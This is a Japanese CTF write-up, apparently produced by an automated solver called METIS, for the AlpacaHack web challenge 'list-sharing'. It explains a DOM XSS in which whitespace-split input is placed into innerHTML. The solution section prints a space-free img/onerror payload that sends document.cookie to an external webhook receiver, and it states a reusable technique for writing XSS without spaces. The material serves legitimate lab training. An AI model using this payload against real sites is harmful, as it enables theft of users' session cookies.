# list-sharing

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily 未解答 (2026-12-01) |
| 問題番号 | list-sharing |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-12-01 15:54 JST） |
| Flag | `⟦answer:alpacahack-daily-未解答-2026-12-01/list-sharing.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | web |
| 問題URL | https://alpacahack.com/daily/challenges/list-sharing |
| METIS run | `a885723f225246fcb8663b61cb9e279a` |

## 概要

静的ページが ?list= の値を空白で区切り、各要素を li.innerHTML に入れる DOM XSS の問題。admin bot の FLAG cookie は HttpOnly でない。

## 解法

空白を使えないので、<img/src="x"onerror=location=`...${document.cookie}`> の形でスラッシュと引用符で属性を区切り、テンプレートリテラルで + を避けた。bot に ?list=... を報告し、外部受信先（webhook.site、マスター指定）に届いた cookie から flag を得た。

## 学び・再利用できる手法

- **空白で分割される入力の XSS は / と引用符で属性を区切る**（web）: 入力が空白で分割される innerHTML 注入では、<img/src="x"onerror=...> のように / と引用符の直後で属性を続け、+ の代わりにテンプレートリテラルを使えば空白なしで XSS が書ける。
  - 適用条件: 入力を \s+ で分割して各要素を innerHTML に入れている

## METISの記録

- 期間: 2026-12-01 15:15 JST 〜 2026-12-01 15:54 JST
- 使用アクション数: 3（official_flag_submission_browser ×1, read_only_artifact_analysis ×1, remote_service_solver_pipe ×1）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-12-01 15:54 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 395,446 | `23e2abbbeb78eb1e1da9e74170a3b0e4d89b6c983f162c02d16ee8da24e0bb96` |
| 01-00-list-sharing.tar.gz | 22,765 | `d50307d214fbc70272882b23f24d60f3cd60348536989af74bdcc49effdd77f7` |
| .metis-remote/3d099972acb84b8eabb57d392272f4d1.recv | 279 | `795da365a251647730e4e7c531110a3e8a97ddc4ebdfec53d9c7466de16e2861` |

### 接続先

- 34.170.146.252:20375

<sub>METIS writeup — 更新: 2026-12-01 16:03 JST</sub>
